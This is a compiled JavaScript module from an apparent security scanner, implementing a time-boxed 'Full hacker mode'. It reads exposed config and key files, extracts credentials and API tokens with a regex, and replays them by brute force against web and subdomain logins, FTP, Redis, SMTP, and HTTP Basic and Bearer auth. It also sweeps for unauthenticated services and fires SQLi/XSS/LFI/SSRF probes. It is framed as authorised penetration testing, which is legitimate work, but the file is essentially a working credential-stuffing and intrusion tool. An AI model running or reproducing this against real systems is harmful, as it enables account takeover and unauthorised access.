"use strict";
// Full hacker mode — the aggressive, time-boxed last stage.
// Authorised runs only (checked by the caller). It takes EVERYTHING the
// scan already found — cracked logins, credentials harvested from exposed
// files, tokens, open ports, subdomains — and replays it everywhere:
// credential reuse across web logins (main + subdomains), FTP/Redis/SMTP
// AUTH, HTTP Basic and Bearer tokens, then a parallel unauthenticated
// service sweep and a web payload sweep. Hard budget (~50s default):
// every phase checks the clock and pair lists are sized to fit, so the
// stage aims to land well under a minute. Successful replays are
// "cracked" findings; the outcome feeds scan history memory.
var __createBinding = (this && this.__createBinding) || (Object.create ? (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    var desc = Object.getOwnPropertyDescriptor(m, k);
    if (!desc || ("get" in desc ? !m.__esModule : desc.writable || desc.configurable)) {
      desc = { enumerable: true, get: function() { return m[k]; } };
    }
    Object.defineProperty(o, k2, desc);
}) : (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    o[k2] = m[k];
}));
var __setModuleDefault = (this && this.__setModuleDefault) || (Object.create ? (function(o, v) {
    Object.defineProperty(o, "default", { enumerable: true, value: v });
}) : function(o, v) {
    o["default"] = v;
});
var __importStar = (this && this.__importStar) || (function () {
    var ownKeys = function(o) {
        ownKeys = Object.getOwnPropertyNames || function (o) {
            var ar = [];
            for (var k in o) if (Object.prototype.hasOwnProperty.call(o, k)) ar[ar.length] = k;
            return ar;
        };
        return ownKeys(o);
    };
    return function (mod) {
        if (mod && mod.__esModule) return mod;
        var result = {};
        if (mod != null) for (var k = ownKeys(mod), i = 0; i < k.length; i++) if (k[i] !== "default") __createBinding(result, mod, k[i]);
        __setModuleDefault(result, mod);
        return result;
    };
})();
Object.defineProperty(exports, "__esModule", { value: true });
exports.runHackerMode = runHackerMode;
const report_1 = require("./report");
const brute = __importStar(require("./brute"));
const httpx = __importStar(require("./http"));
const netx = __importStar(require("./net"));
const packets = __importStar(require("./packets"));
const aiattack_1 = require("./aiattack");
const SEC = "Full hacker mode";
const UA = "LabScope-Hacker/1.0";
const EXTRA_PATHS = [
    "/wp-config.php", "/config.json", "/settings.json", "/application.yml",
    "/database.yml", "/id_rsa", "/server.key", "/private.key", "/backup.zip",
    "/dump.sql", "/.npmrc", "/composer.json",
];
function dedupeCreds(pairs) {
    const seen = new Set();
    const out = [];
    for (const c of pairs) {
        if (!c.user || !c.pass)
            continue;
        const k = `${c.user}\n${c.pass}`;
        if (seen.has(k))
            continue;
        seen.add(k);
        out.push(c);
    }
    return out;
}
async function fetchCapped(url, headers = {}, ms = 5000) {
    const ctl = new AbortController();
    const t = setTimeout(() => ctl.abort(), ms);
    try {
        const res = await netx.proxyFetch(url, { headers: { "user-agent": UA, ...headers }, redirect: "manual", signal: ctl.signal });
        const text = res.status === 200 ? (await res.text().catch(() => "")).slice(0, 100000) : "";
        return { status: res.status, text };
    }
    catch {
        return { status: 0, text: "" };
    }
    finally {
        clearTimeout(t);
    }
}
async function runHackerMode(r, ctx, opts = {}) {
    const budgetMs = opts.budgetMs ?? 50_000;
    const t0 = Date.now();
    const deadline = t0 + budgetMs;
    const left = () => deadline - Date.now();
    const step = opts.step ?? (() => undefined);
    const ipForSvc = ctx.ip || ctx.host;
    let surfaces = 0;
    const crackedLabels = [];
    const foundPairs = dedupeCreds([...ctx.vault]);
    const tokens = [];
    const markCracked = (label) => { crackedLabels.push(label); };
    r.info(SEC, "Hacker sweep armed", `budget ~${Math.round(budgetMs / 1000)}s · vault ${foundPairs.length} found pair(s) · ${ctx.openPorts.length} open port(s) · ${ctx.subs.length} subdomain(s) — found credentials/results will be replayed on every surface`);
    // ---- Phase A: vault expansion — re-read sensitive paths, harvest pairs + tokens ----
    if (ctx.baseUrl && left() > 8000) {
        step("Hacker mode: sweeping sensitive paths, harvesting credentials and tokens");
        const base = ctx.baseUrl.replace(/\/+$/, "");
        const paths = [];
        for (const p of [...aiattack_1.DISC_PATHS, ...EXTRA_PATHS])
            if (!paths.includes(p))
                paths.push(p);
        const hits = [];
        let harvested = 0;
        let answered200 = 0;
        for (const p of paths.slice(0, 18)) {
            if (left() < 6000)
                break;
            const res = await fetchCapped(base + p);
            surfaces++;
            if (res.status !== 200)
                continue;
            answered200++;
            const what = (0, aiattack_1.classifyDisclosure)(p, res.text);
            if (!what)
                continue;
            hits.push(`${p} (${what})`);
            for (const c of (0, aiattack_1.extractCreds)(res.text)) {
                if (!foundPairs.some((e) => e.user === c.user && e.pass === c.pass)) {
                    foundPairs.push(c);
                    harvested++;
                }
            }
            for (const m of res.text.matchAll(/(?:token|api[_-]?key|secret|auth)\s*[:=]\s*"?([A-Za-z0-9_\-.]{8,64})"?/gi)) {
                const tok = m[1];
                if (tok && tok !== "[redacted]" && !tokens.includes(tok) && tokens.length < 6)
                    tokens.push(tok);
            }
        }
        if (hits.length) {
            r.fail(SEC, "Sensitive files readable — hacker sweep", `readable: ${hits.join("; ")}${harvested ? ` — harvested ${harvested} credential pair(s) into the vault` : ""}${tokens.length ? ` · ${tokens.length} token(s) captured for replay` : ""}`);
        }
        else if (answered200) {
            r.info(SEC, "Sensitive-path sweep answered but benign", `${answered200} path(s) returned 200 with no sensitive markers`);
        }
    }
    const allPairs = dedupeCreds([...foundPairs, ...ctx.defaultCreds]);
    // ---- Phase B1: credential reuse on the main web login ----
    const loginUrl = ctx.loginForm?.url ?? (ctx.baseUrl ? `${ctx.baseUrl.replace(/\/+$/, "")}/login` : null);
    if (loginUrl && left() > 6000) {
        step(`Hacker mode: replaying ${allPairs.length} vault/default pairs on ${loginUrl}`);
        surfaces++;
        const cap = Math.min(ctx.maxLoginAttempts, Math.max(6, Math.floor(left() / 2500)));
        const res = await brute.bruteLogin(loginUrl, allPairs, {
            maxAttempts: cap, delayMs: 120,
            userField: ctx.loginForm?.userField ?? "username",
            passField: ctx.loginForm?.passField ?? "password",
        });
        if (res.found) {
            markCracked(`web login ${loginUrl}`);
            if (!foundPairs.some((e) => e.user === res.found.user && e.pass === res.found.pass))
                foundPairs.unshift(res.found);
            r.fail(SEC, `Credential reuse cracked web login (${loginUrl})`, `credentials accepted: ${res.found.user}:${res.found.pass} (tried ${res.tried}) — this pair now replays on every remaining surface`);
        }
        else {
            r.info(SEC, "Web login reuse resisted", `no vault/default pair worked at ${loginUrl} (tried ${res.tried})`);
        }
    }
    // ---- Phase B2: found pairs on subdomain logins ----
    if (foundPairs.length && left() > 8000) {
        const scheme = ctx.baseUrl && ctx.baseUrl.startsWith("https") ? "https" : "http";
        for (const sub of ctx.subs.slice(0, 3)) {
            if (left() < 7000)
                break;
            const url = `${scheme}://${sub}/login`;
            surfaces++;
            step(`Hacker mode: replaying found pairs on ${url}`);
            const res = await brute.bruteLogin(url, foundPairs.slice(0, 8), {
                maxAttempts: Math.min(8, foundPairs.length), delayMs: 120, userField: "username", passField: "password",
            });
            if (res.found) {
                markCracked(`subdomain login ${url}`);
                r.fail(SEC, `Credential reuse cracked subdomain login (${url})`, `credentials accepted: ${res.found.user}:${res.found.pass} (tried ${res.tried})`);
            }
        }
    }
    const authTasks = [];
    if (ctx.openPorts.includes(21) && foundPairs.length) {
        authTasks.push({
            label: "FTP AUTH",
            run: async () => { const x = await brute.checkFtpLogin(ipForSvc, 21, foundPairs.slice(0, 6)); return { found: x.found, detail: x.detail, pairText: x.pair ? `${x.pair.user}:${x.pair.pass}` : undefined }; },
        });
    }
    if (ctx.openPorts.includes(6379)) {
        const pws = dedupeCreds([...foundPairs, ...ctx.defaultCreds.slice(0, 10)]).map((c) => c.pass);
        authTasks.push({
            label: "Redis AUTH",
            run: async () => { const x = await brute.checkRedisAuth(ipForSvc, 6379, pws, 6); return { found: x.found, detail: x.detail, pairText: x.password ? `password ${x.password}` : undefined }; },
        });
    }
    if (ctx.openPorts.includes(25) && foundPairs.length) {
        authTasks.push({
            label: "SMTP AUTH",
            run: async () => { const x = await brute.checkSmtpLogin(ipForSvc, 25, foundPairs.slice(0, 4)); return { found: x.found, detail: x.detail, pairText: x.pair ? `${x.pair.user}:${x.pair.pass}` : undefined }; },
        });
    }
    if (authTasks.length && left() > 6000) {
        step(`Hacker mode: service AUTH reuse (${authTasks.map((t) => t.label).join(", ")})`);
        const results = await Promise.allSettled(authTasks.map((t) => t.run()));
        results.forEach((res, i) => {
            surfaces++;
            const t = authTasks[i];
            if (res.status === "fulfilled" && res.value.found) {
                markCracked(`${t.label} on ${ipForSvc}`);
                r.fail(SEC, `Credential reuse cracked ${t.label}`, `${res.value.detail}${res.value.pairText ? ` — ${res.value.pairText}` : ""}`);
            }
            else if (res.status === "fulfilled") {
                r.info(SEC, `${t.label} reuse resisted`, res.value.detail);
            }
        });
    }
    // ---- Phase B4: HTTP Basic / Bearer token replay against an auth wall ----
    if (ctx.baseUrl && left() > 7000 && (foundPairs.length || tokens.length)) {
        const base = ctx.baseUrl.replace(/\/+$/, "");
        const baseline = await fetchCapped(`${base}/`);
        surfaces++;
        if (baseline.status === 401 || baseline.status === 403) {
            step("Hacker mode: auth wall detected — replaying Basic credentials and Bearer tokens");
            for (const c of foundPairs.slice(0, 4)) {
                if (left() < 5000)
                    break;
                surfaces++;
                const hdr = Buffer.from(`${c.user}:${c.pass}`).toString("base64");
                const res = await fetchCapped(`${base}/`, { authorization: `Basic ${hdr}` });
                if (res.status >= 200 && res.status < 400) {
                    markCracked(`HTTP Basic ${base}/`);
                    r.fail(SEC, "Credential reuse cracked HTTP Basic", `credentials accepted: ${c.user}:${c.pass} at ${base}/ (anonymous was HTTP ${baseline.status})`);
                    break;
                }
            }
            for (const tok of tokens.slice(0, 4)) {
                if (left() < 5000)
                    break;
                surfaces++;
                const res = await fetchCapped(`${base}/`, { authorization: `Bearer ${tok}` });
                if (res.status >= 200 && res.status < 400) {
                    markCracked(`Bearer token ${base}/`);
                    r.fail(SEC, "Token reuse cracked HTTP Bearer", `harvested token accepted at ${base}/ (anonymous was HTTP ${baseline.status})`);
                    break;
                }
            }
        }
    }
    // ---- Phase C: unauthenticated service sweep (parallel) ----
    if (left() > 5000) {
        step("Hacker mode: unauthenticated service sweep on every open port");
        const sweep = [];
        const has = (p) => ctx.openPorts.includes(p);
        if (has(6379) || !ctx.openPorts.length)
            sweep.push({ label: "Redis unauthenticated", run: () => brute.checkRedisNoAuth(ipForSvc, 6379) });
        if (has(9200) || !ctx.openPorts.length)
            sweep.push({ label: "Elasticsearch unauthenticated", run: () => brute.checkElasticNoAuth(ipForSvc, 9200) });
        if (has(21))
            sweep.push({ label: "FTP anonymous login", run: () => brute.checkFtpAnonymous(ipForSvc, 21) });
        if (has(25))
            sweep.push({ label: "SMTP open relay", run: () => brute.checkSmtpOpenRelay(ipForSvc, 25) });
        if (has(11211))
            sweep.push({ label: "Memcached unauthenticated", run: () => brute.checkMemcached(ipForSvc, 11211) });
        if (has(2375) || !ctx.openPorts.length)
            sweep.push({ label: "Docker API", run: () => brute.checkDockerApi(ipForSvc, 2375) });
        sweep.push({ label: "SNMP default community", run: async () => { const sn = await packets.snmpProbe(ipForSvc); return { found: sn.found, detail: sn.detail }; } });
        if (!ctx.isIp)
            sweep.push({ label: "DNS zone transfer", run: () => brute.checkZoneTransfer(ctx.host) });
        const results = await Promise.allSettled(sweep.map((s2) => s2.run()));
        const confirmed = [];
        results.forEach((res, i) => {
            surfaces++;
            const s2 = sweep[i];
            if (res.status === "fulfilled" && res.value.found) {
                confirmed.push(s2.label);
                r.fail(SEC, `Hacker strike — ${s2.label}: confirmed`, res.value.detail);
            }
        });
        r.info(SEC, "Service sweep complete", `${confirmed.length} unauthenticated service(s) exploitable (${confirmed.join(", ") || "none"}) · ${results.length - confirmed.length} resisted/refused · tried: ${sweep.map((x) => x.label).join(", ")}`);
    }
    // ---- Phase D: web payload sweep ----
    if (ctx.baseUrl && left() > 7000) {
        step("Hacker mode: firing web payload sweep (SQLi/XSS/LFI/SSRF/redirect)");
        surfaces++;
        const tmp = new report_1.Report();
        await httpx.activeWebProbes(tmp, ctx.baseUrl);
        const c = tmp.counts();
        const titles = tmp.findings.filter((f) => f.sev === "FAIL" || f.sev === "WARN").slice(0, 3).map((f) => f.title);
        if (c.FAIL)
            r.fail(SEC, "Web payload sweep landed", `active payloads confirmed — ${titles.join("; ")}`);
        else if (c.WARN)
            r.warn(SEC, "Web payload sweep partially landed", titles.join("; "));
        else
            r.info(SEC, "Web payload sweep resisted", "SQLi/XSS/LFI/SSRF/redirect probes were all blocked");
    }
    const elapsedSec = Math.round(((Date.now() - t0) / 1000) * 10) / 10;
    r.info(SEC, "Hacker sweep summary", `${surfaces} surface(s) tried · cracked ${crackedLabels.length} (${crackedLabels.join(", ") || "none"}) · ${elapsedSec}s of ~${Math.round(budgetMs / 1000)}s budget — every found credential/token was replayed everywhere; fix cracked surfaces first`);
    return {
        cracked: crackedLabels.length > 0,
        crackedDetail: crackedLabels.slice(0, 3).join("; "),
        surfacesTried: surfaces,
        elapsedSec,
    };
}
